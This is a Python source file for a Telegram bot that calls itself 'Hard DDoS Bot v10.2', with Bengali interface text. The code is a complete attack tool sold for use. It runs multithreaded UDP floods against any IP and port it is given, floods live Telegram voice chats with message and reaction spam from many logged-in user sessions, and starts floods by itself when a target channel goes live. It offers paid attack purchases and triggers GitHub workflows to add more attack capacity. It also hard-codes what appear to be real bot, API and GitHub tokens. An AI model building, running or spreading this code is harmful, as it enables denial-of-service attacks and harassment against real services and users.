import asyncio, os, random, time, json, socket
from colorama import Fore, init
from telethon import TelegramClient, events, functions, types
from telethon.tl.functions.channels import GetFullChannelRequest
from telethon.errors import FloodWaitError, SessionPasswordNeededError
from telethon.tl.types import ReplyKeyboardMarkup, KeyboardButtonRow, KeyboardButton
from pytgcalls import PyTgCalls
from github import Github

init(autoreset=True)

API_ID = 32062902
API_HASH = "425e40931dfe44fc6dddc81546bfc4e4"
BOT_TOKEN = "9115926822:AAFcsMND9B5cI8c3V744UkcpyQwjYajpfys"

OWNER_ID = 6953927815
BOT_PASSWORD = "000"
LOG_CHANNEL = "@SHADOW_DDOS_OWNER"

GITHUB_TOKEN = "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"
GITHUB_REPO = "https://github.com/abbusiyam117-sketch/siyamddos.git"

bot = TelegramClient("livebot", API_ID, API_HASH)
active_attacks = {}
auto_targets = {}
auto_mode = True
targets = []
stats = {"messages": 0, "reactions": 0, "joins": 0, "failed": 0, "attacks": 0, "udp_packets": 0}
sessions_dir = "sessions"
APPROVED = {}
BANNED = {}
USER_BALANCE = {}
FLOOD_PATTERN = {}
ATTACK_ORDERS = {}

os.makedirs(sessions_dir, exist_ok=True)

def load_data():
    global APPROVED, BANNED, auto_targets, USER_BALANCE
    for fname, attr in [("approved.json", "APPROVED"), ("banned.json", "BANNED"), ("auto_targets.json", "auto_targets"), ("balance.json", "USER_BALANCE")]:
        if os.path.exists(fname):
            with open(fname) as f:
                globals()[attr] = json.load(f)

def save_data(name, data):
    with open(name, "w") as f: json.dump(data, f)

def is_owner(uid): return str(uid) == str(OWNER_ID)
def is_approved(uid): return is_owner(uid) or APPROVED.get(str(uid))
def is_banned(uid): return BANNED.get(str(uid), False)

def load_targets():
    global targets
    if os.path.exists("targets.txt"):
        with open("targets.txt") as f:
            targets = [l.strip() for l in f if l.strip() and not l.startswith("#")]
    else:
        open("targets.txt", "w").close()

def save_target(name):
    if name not in targets:
        targets.append(name)
        with open("targets.txt", "a") as f: f.write(name + "\n")

def remove_target(name):
    if name in targets:
        targets.remove(name)
        with open("targets.txt", "w") as f:
            for t in targets: f.write(t + "\n")

def list_sessions(): return [f for f in os.listdir(sessions_dir) if f.endswith(".session")]

async def log(text):
    try: await bot.send_message(LOG_CHANNEL, text)
    except Exception as e: print(f"{Fore.RED}[!] Log error: {e}")

def get_kb():
    return ReplyKeyboardMarkup(rows=[
        KeyboardButtonRow([KeyboardButton(text="🚀 Attack"), KeyboardButton(text="💣 UDP Attack")]),
        KeyboardButtonRow([KeyboardButton(text="🛒 Buy Attack"), KeyboardButton(text="💰 Balance")]),
        KeyboardButtonRow([KeyboardButton(text="📊 Status"), KeyboardButton(text="🎯 Targets")]),
        KeyboardButtonRow([KeyboardButton(text="🤖 Auto ON"), KeyboardButton(text="🛑 Auto OFF")]),
        KeyboardButtonRow([KeyboardButton(text="➕ Add Session"), KeyboardButton(text="📁 Sessions")]),
        KeyboardButtonRow([KeyboardButton(text="⚡ Health Check"), KeyboardButton(text="📈 Stats")]),
        KeyboardButtonRow([KeyboardButton(text="❓ Help")])
    ], resize=True)

def get_owner_kb():
    return ReplyKeyboardMarkup(rows=[
        KeyboardButtonRow([KeyboardButton(text="🚀 Attack"), KeyboardButton(text="💣 UDP Attack")]),
        KeyboardButtonRow([KeyboardButton(text="🛒 Buy Attack"), KeyboardButton(text="💰 Balance")]),
        KeyboardButtonRow([KeyboardButton(text="📊 Status"), KeyboardButton(text="🎯 Targets")]),
        KeyboardButtonRow([KeyboardButton(text="🤖 Auto ON"), KeyboardButton(text="🛑 Auto OFF")]),
        KeyboardButtonRow([KeyboardButton(text="➕ Add Session"), KeyboardButton(text="📁 Sessions")]),
        KeyboardButtonRow([KeyboardButton(text="⚡ Health Check"), KeyboardButton(text="📈 Stats")]),
        KeyboardButtonRow([KeyboardButton(text="👑 Admin Panel"), KeyboardButton(text="💳 Add Balance")]),
        KeyboardButtonRow([KeyboardButton(text="❓ Help")])
    ], resize=True)

def trigger_github():
    if not GITHUB_TOKEN or not GITHUB_REPO: return False
    try:
        Github(GITHUB_TOKEN).get_repo(GITHUB_REPO).create_dispatch_event(event_type="ddos-trigger", client_payload={"s": "start"})
        return True
    except Exception: return False

def predict_flood(session_name):
    if session_name not in FLOOD_PATTERN: return 0
    pattern = FLOOD_PATTERN[session_name]
    now = time.time()
    recent = [t for t in pattern if now - t < 3600]
    FLOOD_PATTERN[session_name] = recent
    if len(recent) < 2: return 0
    intervals = [recent[i+1] - recent[i] for i in range(len(recent)-1)]
    avg_interval = sum(intervals) / len(intervals)
    time_since_last = now - recent[-1]
    if time_since_last > avg_interval * 0.8: return 1
    return 0

def record_flood(session_name):
    if session_name not in FLOOD_PATTERN: FLOOD_PATTERN[session_name] = []
    FLOOD_PATTERN[session_name].append(time.time())

async def udp_flood(ip, port, duration, stop_flag, payload_size=1024):
    try:
        ip_addr = socket.gethostbyname(ip)
    except Exception as e:
        print(f"{Fore.RED}[!] UDP resolve error: {e}")
        return
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024 * 1024)
    except Exception: pass
    end = time.time() + duration
    payload = os.urandom(payload_size)
    while time.time() < end and not stop_flag["stop"]:
        try:
            sock.sendto(payload, (ip_addr, port))
            stats["udp_packets"] += 1
        except Exception:
            stats["failed"] += 1
        await asyncio.sleep(0)
    sock.close()

async def run_udp_attack(ip, port, duration, threads=50, notify=None, auto=False):
    key = f"udp_{ip}_{port}"
    if key in active_attacks:
        if notify: await notify("⚠️ এই IP:port এ আগেই UDP অ্যাটাক চলছে!")
        return
    active_attacks[key] = {"stop": False, "start": time.time(), "packets": 0}
    stop_flag = active_attacks[key]
    trigger_github()
    stats["attacks"] += 1

    tag = "🤖 AUTO " if auto else ""
    await log(
        f"💣 **{tag}UDP ATTACK STARTED**\n\n"
        f"**Target:** `{ip}:{port}`\n"
        f"**Duration:** {duration}s\n"
        f"**Threads:** {threads}\n"
        f"**Mode:** {'Auto (Live detected)' if auto else 'Manual'}\n"
        f"**Time:** {time.strftime('%H:%M:%S')}"
    )
    if notify:
        await notify(f"💣 {tag}UDP ATTACK STARTED\nIP: {ip}:{port}\nDuration: {duration}s\nThreads: {threads}")

    start_packets = stats["udp_packets"]
    tasks = [asyncio.create_task(udp_flood(ip, port, duration, stop_flag)) for _ in range(threads)]
    await asyncio.gather(*tasks, return_exceptions=True)

    sent = stats["udp_packets"] - start_packets
    active_attacks.pop(key, None)
    if notify: await notify(f"✅ {tag}UDP Attack Finished. Packets: {sent}")
    await log(
        f"✅ **{tag}UDP ATTACK FINISHED**\n\n"
        f"**Target:** `{ip}:{port}`\n"
        f"**Packets Sent:** {sent}\n"
        f"**Duration:** {duration}s\n"
        f"**Time:** {time.strftime('%H:%M:%S')}"
    )

async def heavy_spam(client, channel, duration, stop_flag, session_name):
    end = time.time() + duration
    msgs = ["🔥", "lag", "....", "!!!!", "go go", ".", "💀", "??", "!!!", "....."]
    while time.time() < end and not stop_flag["stop"]:
        if predict_flood(session_name):
            await asyncio.sleep(5)
            continue
        try:
            await client.send_message(channel, random.choice(msgs))
            stats["messages"] += 1
            recent = await client.get_messages(channel, limit=1)
            if recent:
                await client(functions.messages.SendReactionRequest(
                    peer=channel, msg_id=recent[0].id,
                    reaction=[types.ReactionEmoji(emoticon=random.choice(["🔥","💯","😱","🎉","💀","🤯"]))]
                ))
                stats["reactions"] += 1
        except FloodWaitError as e:
            record_flood(session_name)
            await asyncio.sleep(min(e.seconds, 5))
        except Exception: stats["failed"] += 1
        await asyncio.sleep(0.05)

async def run_attack(channel, duration=120, notify=None):
    if channel in active_attacks:
        if notify: await notify("⚠️ এই চ্যানেলে আগেই অ্যাটাক চলছে!")
        return
    sessions = list_sessions()
    if not sessions:
        if notify: await notify("❌ কোনো সেশন নেই।")
        return
    try:
        full = await bot(GetFullChannelRequest(channel))
        if not full.full_chat.call:
            if notify: await notify("❌ লাইভ নেই।")
            return
    except Exception:
        if notify: await notify("❌ চ্যানেল পাওয়া যায়নি।")
        return
    active_attacks[channel] = {"stop": False, "joined": 0, "start": time.time()}
    stop_flag = active_attacks[channel]
    clients, joined = [], 0
    trigger_github()
    stats["attacks"] += 1

    await log(f"🚀 **ATTACK STARTED**\nTarget: `{channel}`\nSessions: {len(sessions)}\nDuration: {duration}s")

    join_tasks = []
    for f in sessions:
        sess = os.path.join(sessions_dir, f)
        async def join_one(sess=sess):
            nonlocal joined
            try:
                client = TelegramClient(sess, API_ID, API_HASH)
                await client.connect()
                if not await client.is_user_authorized():
                    await client.disconnect(); return
                call = PyTgCalls(client)
                await call.start()
                await call.join_group_call(channel)
                clients.append(client)
                asyncio.create_task(heavy_spam(client, channel, duration, stop_flag, f))
                joined += 1; stats["joins"] += 1
            except Exception: stats["failed"] += 1
        join_tasks.append(join_one())
        if len(join_tasks) >= 20:
            await asyncio.gather(*join_tasks, return_exceptions=True); join_tasks = []
    if join_tasks: await asyncio.gather(*join_tasks, return_exceptions=True)

    active_attacks[channel]["joined"] = joined
    if joined == 0:
        if notify: await notify("❌ কোনো অ্যাকাউন্ট জয়েন করতে পারেনি।")
        await log(f"❌ **ATTACK FAILED**\nTarget: `{channel}`\nReason: 0 accounts.")
        active_attacks.pop(channel, None); return

    if notify:
        await notify(f"🔥 ATTACK STARTED\nTarget: {channel}\nAccounts: {joined}")

    await asyncio.sleep(duration)
    for c in clients:
        try: await c.disconnect()
        except Exception: pass

    active_attacks.pop(channel, None)
    if notify: await notify("✅ Attack Finished.")

    await log(
        f"✅ **ATTACK FINISHED**\nTarget: `{channel}`\nAccounts: {joined}\n"
        f"Messages: {stats['messages']}\nReactions: {stats['reactions']}"
    )

async def auto_monitor():
    global auto_mode
    live_tracker = {}
    while True:
        if auto_mode and auto_targets:
            for channel, info in list(auto_targets.items()):
                if not info.get("enabled", True): continue
                udp = info.get("udp")
                if not udp: continue
                udp_key = f"udp_{udp['ip']}_{udp['port']}"
                if udp_key in active_attacks: continue
                try:
                    full = await bot(GetFullChannelRequest(channel))
                    is_live = bool(full.full_chat.call)
                    was_live = live_tracker.get(channel, False)
                    if is_live and not was_live:
                        live_tracker[channel] = True
                        ip, port = udp["ip"], udp["port"]
                        threads = udp.get("threads", 50)
                        duration = udp.get("duration", 300)
                        await log(
                            f"🎯 **LIVE DETECTED**\n\n"
                            f"**Channel:** `{channel}`\n"
                            f"**UDP Target:** `{ip}:{port}`\n"
                            f"**Threads:** {threads}\n"
                            f"**Duration:** {duration}s\n"
                            f"**Action:** Auto UDP attack starting...\n"
                            f"**Time:** {time.strftime('%H:%M:%S')}"
                        )
                        asyncio.create_task(run_udp_attack(ip, port, duration, threads, auto=True))
                    elif not is_live and was_live:
                        live_tracker[channel] = False
                        if udp_key in active_attacks:
                            active_attacks[udp_key]["stop"] = True
                        await log(
                            f"🔴 **LIVE ENDED**\n\n"
                            f"**Channel:** `{channel}`\n"
                            f"**UDP Target:** `{udp['ip']}:{udp['port']}`\n"
                            f"**Action:** Stopping UDP attack...\n"
                            f"**Time:** {time.strftime('%H:%M:%S')}"
                        )
                except Exception: pass
                await asyncio.sleep(2)
        await asyncio.sleep(8)

async def periodic_status():
    while True:
        await asyncio.sleep(300)
        try:
            await log(
                f"📊 **STATUS**\nActive: {len(active_attacks)}\nAuto: {len(auto_targets)}\n"
                f"Sessions: {len(list_sessions())}\nMessages: {stats['messages']}\n"
                f"Reactions: {stats['reactions']}\nUDP Packets: {stats['udp_packets']}\nAttacks: {stats['attacks']}"
            )
        except Exception: pass

@bot.on(events.NewMessage)
async def handler(e):
    global GITHUB_TOKEN, GITHUB_REPO, auto_mode, auto_targets, LOG_CHANNEL, USER_BALANCE
    uid = e.sender_id
    txt = (e.raw_text or "").strip()
    low = txt.lower()

    if is_banned(uid):
        await e.reply("🚫 তুমি ব্যান হয়েছো।")
        return

    if not is_approved(uid):
        if low.startswith("/approve"):
            parts = txt.split()
            if len(parts) < 2: await e.reply("Usage: `/approve <password>`"); return
            if parts[1] == BOT_PASSWORD:
                APPROVED[str(uid)] = True; save_data("approved.json", APPROVED)
                await e.reply("✅ Approved.", buttons=get_kb())
            else: await e.reply("❌ ভুল পাসওয়ার্ড।")
            return
        await e.reply("🔒 বট লক। `/approve <password>` পাঠাও।")
        return

    if low in ("👑 admin panel", "/admin") and is_owner(uid):
        users = list(APPROVED.keys()); banned = list(BANNED.keys())
        await e.reply(
            f"👑 **ADMIN PANEL**\n\n**Approved:** {len(users)}\n"
            + ("\n".join([f"• `{u}`" for u in users]) if users else "কেউ নেই") +
            f"\n\n**Banned:** {len(banned)}\n"
            + ("\n".join([f"• `{u}`" for u in banned]) if banned else "কেউ নেই") +
            f"\n\n**Commands:**\n`/removeuser <id>`\n`/banuser <id>`\n`/unbanuser <id>`\n`/adduser <id>`\n`/setlog @channel`\n`/addbalance <id> <amount>`",
            buttons=get_owner_kb()
        ); return

    if low.startswith("/setlog") and is_owner(uid):
        parts = txt.split()
        if len(parts) < 2: await e.reply("Usage: `/setlog @channel`", buttons=get_owner_kb()); return
        LOG_CHANNEL = parts[1]
        with open("log_channel.txt", "w") as f: f.write(LOG_CHANNEL)
        await e.reply(f"✅ Log channel: {LOG_CHANNEL}", buttons=get_owner_kb()); return

    if low.startswith("/addbalance") and is_owner(uid):
        parts = txt.split()
        if len(parts) < 3: await e.reply("Usage: `/addbalance <id> <amount>`", buttons=get_owner_kb()); return
        tid, amt = parts[1], float(parts[2])
        USER_BALANCE[tid] = USER_BALANCE.get(tid, 0) + amt
        save_data("balance.json", USER_BALANCE)
        await e.reply(f"✅ {tid} এ ৳{amt} যোগ। নতুন: ৳{USER_BALANCE[tid]}", buttons=get_owner_kb())
        try: await bot.send_message(int(tid), f"💰 ৳{amt} যোগ। মোট: ৳{USER_BALANCE[tid]}")
        except Exception: pass
        return

    if low.startswith("/removeuser") and is_owner(uid):
        parts = txt.split()
        if len(parts) < 2: await e.reply("Usage: `/removeuser <id>`", buttons=get_owner_kb()); return
        tid = parts[1]
        if tid in APPROVED:
            del APPROVED[tid]; save_data("approved.json", APPROVED)
            await e.reply(f"✅ {tid} রিমুভ।", buttons=get_owner_kb())
            try: await bot.send_message(int(tid), "🚫 অ্যাক্সেস বাতিল।")
            except Exception: pass
        else: await e.reply("❌ নেই।", buttons=get_owner_kb())
        return

    if low.startswith("/banuser") and is_owner(uid):
        parts = txt.split()
        if len(parts) < 2: await e.reply("Usage: `/banuser <id>`", buttons=get_owner_kb()); return
        tid = parts[1]; BANNED[tid] = True
        if tid in APPROVED: del APPROVED[tid]
        save_data("banned.json", BANNED); save_data("approved.json", APPROVED)
        await e.reply(f"🚫 {tid} ব্যান।", buttons=get_owner_kb()); return

    if low.startswith("/unbanuser") and is_owner(uid):
        parts = txt.split()
        if len(parts) < 2: await e.reply("Usage: `/unbanuser <id>`", buttons=get_owner_kb()); return
        tid = parts[1]
        if tid in BANNED: del BANNED[tid]; save_data("banned.json", BANNED)
        await e.reply(f"✅ {tid} আনব্যান।", buttons=get_owner_kb()); return

    if low.startswith("/adduser") and is_owner(uid):
        parts = txt.split()
        if len(parts) < 2: await e.reply("Usage: `/adduser <id>`", buttons=get_owner_kb()); return
        APPROVED[parts[1]] = True; save_data("approved.json", APPROVED)
        await e.reply(f"✅ {parts[1]} অ্যাপ্রুভ।", buttons=get_owner_kb()); return

    if low in ("/start", "start", "❓ help", "/help", "help"):
        kb = get_owner_kb() if is_owner(uid) else get_kb()
        bal = USER_BALANCE.get(str(uid), 0)
        await e.reply(
            f"Hard DDoS Bot v10.2 ⚡\n\n**ব্যালেন্স:** ৳{bal}\n\n"
            f"**Chat Attack:** `/attack @channel 120`\n"
            f"**UDP Attack:** `/udpattack <ip> <port> <duration> [threads]`\n"
            f"**Auto (Live→UDP):** `/auto @channel <ip>:<port> [duration] [threads]`\n\n"
            f"**উদাহরণ:**\n"
            f"`/auto @channel 1.2.3.4:80 300 100`\n"
            f"চ্যানেলে লাইভ খুললেই ১.২.৩.৪:৮০ তে UDP অ্যাটাক দেবে।",
            buttons=kb
        ); return

    if low in ("💣 udp attack", "/udp"):
        await e.reply(
            f"💣 **UDP Attack**\n\n"
            f"**Format:** `/udpattack <ip> <port> <duration> [threads]`\n\n"
            f"**উদাহরণ:** `/udpattack 1.2.3.4 80 60 100`",
            buttons=get_kb()
        ); return

    if low.startswith("/udpattack"):
        parts = txt.split()
        if len(parts) < 4:
            await e.reply("Usage: `/udpattack <ip> <port> <duration> [threads]`", buttons=get_kb())
            return
        ip = parts[1]
        try:
            port = int(parts[2]); duration = int(parts[3])
        except ValueError:
            await e.reply("Port আর duration সংখ্যা হতে হবে।", buttons=get_kb()); return
        threads = int(parts[4]) if len(parts) > 4 and parts[4].isdigit() else 50
        threads = min(threads, 500)
        if not (1 <= port <= 65535):
            await e.reply("Port ১-৬৫৫৩৫ এর মধ্যে হতে হবে।", buttons=get_kb()); return
        msg = await e.reply(f"💣 UDP Attack starting...\nIP: {ip}:{port}\nDuration: {duration}s\nThreads: {threads}")
        asyncio.create_task(run_udp_attack(ip, port, duration, threads, notify=msg.edit))
        return

    if low.startswith("/auto "):
        parts = txt.split()
        if len(parts) < 3:
            await e.reply(
                "Usage: `/auto @channel <ip>:<port> [duration] [threads]`\n"
                "উদাহরণ: `/auto @channel 1.2.3.4:80 300 100`",
                buttons=get_kb()
            ); return
        channel = parts[1]
        udp_str = parts[2]
        if ":" not in udp_str:
            await e.reply("UDP টার্গেট `<ip>:<port>` ফরম্যাটে দাও। উদাহরণ: `1.2.3.4:80`", buttons=get_kb()); return
        try:
            ip, port = udp_str.split(":")
            port = int(port)
            if not (1 <= port <= 65535):
                raise ValueError
        except Exception:
            await e.reply("ভুল IP:port ফরম্যাট। উদাহরণ: `1.2.3.4:80`", buttons=get_kb()); return
        duration = int(parts[3]) if len(parts) > 3 and parts[3].isdigit() else 300
        threads = int(parts[4]) if len(parts) > 4 and parts[4].isdigit() else 50
        threads = min(threads, 500)
        auto_targets[channel] = {
            "enabled": True,
            "added": time.time(),
            "udp": {"ip": ip, "port": port, "duration": duration, "threads": threads}
        }
        save_data("auto_targets.json", auto_targets)
        await e.reply(
            f"🤖 Auto সেট হয়েছে:\n\n"
            f"**Channel:** {channel}\n"
            f"**UDP Target:** {ip}:{port}\n"
            f"**Duration:** {duration}s\n"
            f"**Threads:** {threads}\n\n"
            f"এই চ্যানেলে লাইভ খুললেই বট নিজে নিজে UDP অ্যাটাক দেবে।",
            buttons=get_kb()
        )
        await log(
            f"🤖 **AUTO UDP SET**\n\n"
            f"**Channel:** `{channel}`\n"
            f"**UDP:** `{ip}:{port}`\n"
            f"**Duration:** {duration}s\n"
            f"**Threads:** {threads}\n"
            f"**By:** `{uid}`"
        )
        return

    if low in ("/autolist", "autolist"):
        if not auto_targets: await e.reply("📭 নেই।", buttons=get_kb())
        else:
            lines = []
            for ch, i in auto_targets.items():
                u = i.get("udp", {})
                lines.append(f"• {ch} → {u.get('ip','?')}:{u.get('port','?')} ({u.get('duration',300)}s, {u.get('threads',50)}t) — {'ON' if i.get('enabled') else 'OFF'}")
            await e.reply("🤖 Auto Targets:\n" + "\n".join(lines), buttons=get_kb())
        return

    if low.startswith("/autoremove"):
        parts = txt.split()
        if len(parts) < 2: await e.reply("Usage: `/autoremove @channel`", buttons=get_kb()); return
        ch = parts[1]
        if ch in auto_targets:
            del auto_targets[ch]; save_data("auto_targets.json", auto_targets)
            await e.reply(f"✅ বাদ: {ch}", buttons=get_kb())
            await log(f"🗑️ **AUTO REMOVED**\nChannel: `{ch}`")
        else: await e.reply("❌ নেই।", buttons=get_kb())
        return

    if low.startswith("/addtarget"):
        parts = txt.split()
        if len(parts) < 2: await e.reply("Usage: `/addtarget @channel`", buttons=get_kb()); return
        save_target(parts[1]); await e.reply(f"✅ Target: {parts[1]}", buttons=get_kb()); return

    if low.startswith("/removetarget"):
        parts = txt.split()
        if len(parts) < 2: await e.reply("Usage: `/removetarget @channel`", buttons=get_kb()); return
        remove_target(parts[1]); await e.reply(f"✅ Removed: {parts[1]}", buttons=get_kb()); return

    if low in ("🎯 targets", "/targets"):
        if not targets: await e.reply("📭 নেই।", buttons=get_kb())
        else: await e.reply("🎯 Targets:\n" + "\n".join([f"• {t}" for t in targets]), buttons=get_kb())
        return

    if low in ("🤖 auto on", "/auto_start"):
        auto_mode = True; await e.reply("🤖 Auto ON.", buttons=get_kb()); return

    if low in ("🛑 auto off", "/auto_stop"):
        auto_mode = False; await e.reply("🛑 Auto OFF.", buttons=get_kb()); return

    if low in ("📊 status", "/status"):
        running = "\n".join([f"• {ch}" for ch in active_attacks]) or "কোনো অ্যাটাক চলছে না"
        await e.reply(f"Active: {len(active_attacks)}\nAuto: {'ON' if auto_mode else 'OFF'}\nAuto Targets: {len(auto_targets)}\nSessions: {len(list_sessions())}\nUDP Packets: {stats['udp_packets']}\nRunning:\n{running}", buttons=get_kb()); return

    if low in ("📈 stats", "/stats"):
        await e.reply(f"📈 Stats:\nMessages: {stats['messages']}\nReactions: {stats['reactions']}\nJoins: {stats['joins']}\nFailed: {stats['failed']}\nAttacks: {stats['attacks']}\nUDP Packets: {stats['udp_packets']}", buttons=get_kb()); return

    if low in ("📁 sessions", "/sessions"):
        ss = list_sessions()
        if not ss: await e.reply("📭 নেই।", buttons=get_kb())
        else: await e.reply(f"📁 Sessions ({len(ss)}):\n" + "\n".join([f"• {s}" for s in ss]), buttons=get_kb())
        return

    if low in ("⚡ health check", "/health"):
        await e.reply("⏳ Checking...")
        good, dead = 0, 0
        for f in list_sessions():
            try:
                c = TelegramClient(os.path.join(sessions_dir, f), API_ID, API_HASH)
                await c.connect()
                if await c.is_user_authorized(): good += 1
                else: dead += 1
                await c.disconnect()
            except Exception: dead += 1
        await e.reply(f"⚡ Health:\n✅ Active: {good}\n❌ Dead: {dead}", buttons=get_kb()); return

    if low.startswith("/attack") or low == "🚀 attack":
        if low == "🚀 attack": await e.reply("Usage: `/attack @channel 120`", buttons=get_kb()); return
        parts = txt.split()
        if len(parts) < 3: await e.reply("Usage: `/attack <channel> <duration>`", buttons=get_kb()); return
        try: duration = int(parts[2])
        except ValueError: await e.reply("Duration must be a number.", buttons=get_kb()); return
        msg = await e.reply("⏳ Starting...")
        asyncio.create_task(run_attack(parts[1], duration, notify=msg.edit)); return

    if low == "🔑 github":
        await e.reply("🔑 `GITHUB_TOKEN <token> <repo>`", buttons=get_kb()); return

    if low.startswith("github_token "):
        parts = txt.split()
        if len(parts) < 3: await e.reply("Usage: `GITHUB_TOKEN <token> <repo>`", buttons=get_kb()); return
        GITHUB_TOKEN, GITHUB_REPO = parts[1], parts[2]
        with open(".env", "w") as f: f.write(f"{GITHUB_TOKEN}\n{GITHUB_REPO}\n")
        await e.reply("✅ GitHub set.", buttons=get_kb()); return

    if low == "➕ add session":
        await e.reply("➕ ফোন নম্বর পাঠাও (`+8801xxxxxxxxx`)\nঅথবা `.session` ফাইল ভয়েস মেসেজে পাঠাও।", buttons=get_kb()); return

    if e.media and e.voice:
        try:
            f = await e.download_media(file=sessions_dir)
            if f.endswith(".session"): await e.reply(f"✅ Session: {os.path.basename(f)}", buttons=get_kb())
            else: os.remove(f); await e.reply("❌ .session ফাইল পাঠাও।", buttons=get_kb())
        except Exception as ex: await e.reply(f"❌ {ex}", buttons=get_kb())
        return

    if low.startswith("+") and len(txt) > 5 and txt[1].isdigit():
        phone = txt.split()[0]
        try:
            client = TelegramClient(os.path.join(sessions_dir, f"user_{phone}"), API_ID, API_HASH)
            await client.connect()
            if not await client.is_user_authorized():
                await client.send_code_request(phone)
                await e.reply(f"📩 কোড পাঠানো হয়েছে {phone} এ। `CODE {phone} <code>` পাঠাও।", buttons=get_kb())
                active_attacks[f"pending_{phone}"] = {"client": client}
            else:
                await client.disconnect(); await e.reply("✅ অলরেডি।", buttons=get_kb())
        except Exception as ex: await e.reply(f"❌ {ex}", buttons=get_kb())
        return

    if low.startswith("code "):
        parts = txt.split()
        if len(parts) < 3: await e.reply("Usage: `CODE <phone> <code>`", buttons=get_kb()); return
        phone, code = parts[1], parts[2]
        pending = active_attacks.get(f"pending_{phone}")
        if not pending: await e.reply("❌ পেন্ডিং নেই।", buttons=get_kb()); return
        client = pending["client"]
        try: await client.sign_in(phone, code)
        except SessionPasswordNeededError: await e.reply(f"🔐 2FA। `PASS {phone} <password>`", buttons=get_kb()); return
        except Exception as ex: await e.reply(f"❌ {ex}", buttons=get_kb()); return
        await client.disconnect()
        active_attacks.pop(f"pending_{phone}", None)
        await e.reply("✅ সেশন যোগ।", buttons=get_kb()); return

    if low.startswith("pass "):
        parts = txt.split()
        if len(parts) < 3: await e.reply("Usage: `PASS <phone> <password>`", buttons=get_kb()); return
        phone, password = parts[1], parts[2]
        pending = active_attacks.get(f"pending_{phone}")
        if not pending: await e.reply("❌ পেন্ডিং নেই।", buttons=get_kb()); return
        client = pending["client"]
        try:
            await client.sign_in(password=password)
            await client.disconnect()
            active_attacks.pop(f"pending_{phone}", None)
            await e.reply("✅ সেশন যোগ।", buttons=get_kb())
        except Exception as ex: await e.reply(f"❌ {ex}", buttons=get_kb())
        return

async def main():
    global GITHUB_TOKEN, GITHUB_REPO, LOG_CHANNEL
    if os.path.exists(".env"):
        with open(".env") as f:
            lines = [l.strip() for l in f if l.strip()]
        if len(lines) >= 2: GITHUB_TOKEN, GITHUB_REPO = lines[0], lines[1]
    if os.path.exists("log_channel.txt"):
        with open("log_channel.txt") as f: LOG_CHANNEL = f.read().strip()
    load_data()
    await bot.start(bot_token=BOT_TOKEN)
    load_targets()
    asyncio.create_task(auto_monitor())
    asyncio.create_task(periodic_status())
    print(f"{Fore.GREEN}[+] Hard DDoS v10.2 Online! Owner: {OWNER_ID}")
    print(f"{Fore.CYAN}[+] Auto targets: {len(auto_targets)}")
    await bot.run_until_disconnected()

if __name__ == "__main__":
    asyncio.run(main())